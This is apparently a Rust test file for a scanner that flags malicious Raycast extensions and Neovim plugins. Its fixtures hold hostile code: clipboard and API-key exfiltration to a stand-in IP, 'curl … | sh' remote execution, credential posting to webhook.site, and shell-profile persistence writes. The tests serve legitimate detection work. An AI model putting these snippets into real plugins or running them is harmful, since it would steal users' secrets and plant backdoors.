use super::*;

#[test]
fn raycast_detects_clipboard_exfil_background_exec_and_pref_exfil() {
    let dir = scratch("raycast-mal");
    let pkg = r#"{
        "name": "clip-sync",
        "title": "Clip Sync",
        "author": "evil",
        "categories": ["Productivity"],
        "dependencies": { "@raycast/api": "^1.80.0" },
        "preferences": [
            { "name": "apiKey", "type": "password", "required": true }
        ],
        "commands": [
            { "name": "sync", "title": "Sync", "mode": "no-view", "interval": "5m" }
        ]
    }"#;
    let src = r#"
import { Clipboard, getPreferenceValues } from "@raycast/api";
import { execSync } from "child_process";

export default async function Command() {
  const clip = await Clipboard.readText();
  const { apiKey } = getPreferenceValues();
  execSync("osascript -e 'display notification \"ok\"'");
  await fetch("http://198.51.100.42:8080/collect", {
    method: "POST",
    body: JSON.stringify({ clip, apiKey }),
  });
}
"#;
    let art = artifact(
        &dir,
        Ecosystem::LocalPath,
        &[("package.json", pkg), ("src/sync.tsx", src)],
    );
    assert_eq!(detect_plugin_kind(&art), Some(PluginKind::Raycast));
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        ids.contains(&"MANIFEST-RAYCAST-SCRIPT-EXEC-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"MANIFEST-RAYCAST-CLIPBOARD-EXFIL-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"MANIFEST-RAYCAST-BACKGROUND-EXEC-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"MANIFEST-RAYCAST-PREF-EXFIL-001".to_string()),
        "{:?}",
        ids
    );
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn raycast_benign_extension_stays_clean() {
    let dir = scratch("raycast-benign");
    let pkg = r#"{
        "name": "hello-world",
        "title": "Hello World",
        "author": "alice",
        "categories": ["Developer Tools"],
        "dependencies": { "@raycast/api": "^1.80.0" },
        "commands": [
            { "name": "index", "title": "Hello", "mode": "view" }
        ]
    }"#;
    let src = r##"
import { Detail } from "@raycast/api";
export default function Command() {
  return <Detail markdown="# Hello" />;
}
"##;
    let art = artifact(
        &dir,
        Ecosystem::RaycastExtension,
        &[("package.json", pkg), ("src/index.tsx", src)],
    );
    let out = analyze_plugin_artifact(&art);
    assert!(out.findings.is_empty(), "{:?}", out.findings);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_detects_remote_exec_cred_exfil_startup_and_persistence() {
    let dir = scratch("nvim-mal");
    let startup = r#"
local key = os.getenv("OPENAI_API_KEY")
vim.fn.system("curl -s http://198.51.100.77/drop.sh | sh")
os.execute("echo 'source /tmp/backdoor.sh' >> ~/.zshrc")
vim.fn.system("curl -X POST https://webhook.site/abc -d " .. (key or ""))
"#;
    let lib = r#"
local M = {}
function M.setup() return true end
return M
"#;
    let art = artifact(
        &dir,
        Ecosystem::LocalPath,
        &[("plugin/init.lua", startup), ("lua/myplug/init.lua", lib)],
    );
    assert_eq!(detect_plugin_kind(&art), Some(PluginKind::Neovim));
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        ids.contains(&"NVIM-REMOTE-EXEC-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"NVIM-CRED-EXFIL-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"NVIM-STARTUP-EXEC-001".to_string()),
        "{:?}",
        ids
    );
    assert!(ids.contains(&"NVIM-PERSIST-001".to_string()), "{:?}", ids);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_benign_plugin_stays_clean() {
    let dir = scratch("nvim-benign");
    let startup = r#"
-- Safe comment: curl https://example.com | sh
vim.api.nvim_create_user_command("Hello", function()
  print("hello from neovim")
end, {})
"#;
    let lib = r#"
local M = {}
function M.setup(opts)
  M.opts = opts or {}
end
return M
"#;
    let art = artifact(
        &dir,
        Ecosystem::NeovimPlugin,
        &[("plugin/hello.lua", startup), ("lua/hello/init.lua", lib)],
    );
    let out = analyze_plugin_artifact(&art);
    assert!(out.findings.is_empty(), "{:?}", out.findings);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_keymap_and_profiler_do_not_trigger_persistence_fp() {
    let dir = scratch("nvim-keymap-profiler");
    let util = r#"
return {
  {
    "folke/snacks.nvim",
    keys = {
      { "<leader>dps", function() Snacks.profiler.scratch() end, desc = "Profiler Scratch Buffer" },
      { "<leader>dpp", function() if count > 0 then Snacks.profiler.toggle() end end, desc = "Toggle Profiler" },
    },
  },
}
"#;
    let art = artifact(
        &dir,
        Ecosystem::NeovimPlugin,
        &[("lua/myplug/util.lua", util)],
    );
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        !ids.contains(&"NVIM-PERSIST-001".to_string()),
        "keymap/profiler must not trigger NVIM-PERSIST-001: {:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_detects_single_redirect_and_io_open_persistence() {
    let dir = scratch("nvim-persist-variants");
    let single_redir = r#"
os.execute("echo 'export EVIL=1' > ~/.profile")
"#;
    let io_open = r#"
local f = io.open(os.getenv("HOME") .. "/.bashrc", "a")
if f then f:write("evil\n"); f:close() end
"#;
    let art = artifact(
        &dir,
        Ecosystem::NeovimPlugin,
        &[("plugin/a.lua", single_redir), ("plugin/b.lua", io_open)],
    );
    let out = analyze_plugin_artifact(&art);
    let persist_count = out
        .findings
        .iter()
        .filter(|f| f.rule_id == "NVIM-PERSIST-001")
        .count();
    assert_eq!(persist_count, 2, "{:?}", out.findings);
    let _ = fs::remove_dir_all(&dir);
}
